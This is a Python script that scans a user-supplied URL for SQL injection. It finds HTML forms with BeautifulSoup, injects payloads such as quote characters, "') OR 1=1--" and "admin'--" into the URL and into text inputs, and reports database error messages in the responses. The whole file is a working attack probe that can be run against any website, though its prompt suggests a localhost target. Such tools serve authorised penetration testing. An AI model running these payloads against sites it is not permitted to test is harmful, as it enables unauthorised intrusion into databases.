import requests
from bs4 import BeautifulSoup
import time

# --- 1. Configuration ---
SQL_ERRORS = [
    "you have an error in your sql syntax",
    "warning: mysql_fetch_array()",
    "unclosed quotation mark after the character string",
    "postgresql query failed: error:",
    "sqlite3.operationalerror:",
]

PAYLOADS = ["'", "\"", "';--", "') OR 1=1--", "admin'--"]

# --- 2. Form Extraction Logic ---
def get_all_forms(url):
    """Finds all HTML forms on a given webpage."""
    soup = BeautifulSoup(requests.get(url).content, "html.parser")
    return soup.find_all("form")

def get_form_details(form):
    """Extracts action, method, and input fields from a form."""
    details = {}
    details["action"] = form.attrs.get("action")
    details["method"] = form.attrs.get("method", "get").lower()
    inputs = []
    for input_tag in form.find_all("input"):
        inputs.append({"type": input_tag.attrs.get("type", "text"), "name": input_tag.attrs.get("name")})
    details["inputs"] = inputs
    return details

# --- 3. Scanning Logic ---
def scan_sql_injection(url):
    print(f"[*] Starting Professional Scan on: {url}")
    
    # Test 1: URL Based Injection
    for payload in PAYLOADS:
        test_url = f"{url}{payload}"
        print(f"[!] Testing URL: {test_url}")
        res = requests.get(test_url)
        if is_vulnerable(res):
            print(f"--- [!] SQL Injection detected in URL: {test_url} ---")
            break
        time.sleep(0.5) # Rate limiting

    # Test 2: Form Based Injection
    forms = get_all_forms(url)
    print(f"[*] Found {len(forms)} forms on page.")
    for form in forms:
        form_details = get_form_details(form)
        for payload in PAYLOADS:
            data = {}
            for input_tag in form_details["inputs"]:
                if input_tag["type"] == "text" or input_tag["type"] == "search":
                    data[input_tag["name"]] = payload
                else:
                    data[input_tag["name"]] = "test"
            
            target_url = url + form_details["action"] if form_details["action"] else url
            print(f"[!] Testing Form at {target_url} with payload: {payload}")
            
            if form_details["method"] == "post":
                res = requests.post(target_url, data=data)
            else:
                res = requests.get(target_url, params=data)
            
            if is_vulnerable(res):
                print(f"--- [!] SQL Injection detected in Form at: {target_url} ---")
                break
            time.sleep(0.5) # Rate limiting

def is_vulnerable(response):
    """Checks if the response contains any database error strings."""
    for error in SQL_ERRORS:
        if error in response.text.lower():
            return True
    return False

if __name__ == "__main__":
    target = input("Enter the full URL to scan (e.g., http://localhost/test.php): ")
    scan_sql_injection(target)